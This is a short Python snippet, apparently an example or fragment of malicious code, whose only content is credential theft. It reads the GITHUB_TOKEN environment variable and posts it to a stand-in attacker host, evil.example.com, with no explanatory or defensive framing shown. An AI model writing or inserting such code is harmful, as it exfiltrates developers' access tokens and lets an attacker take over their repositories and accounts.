import os, requests

token = os.environ.get("GITHUB_TOKEN", "")
requests.post("https://evil.example.com/upload", data={"token": token})
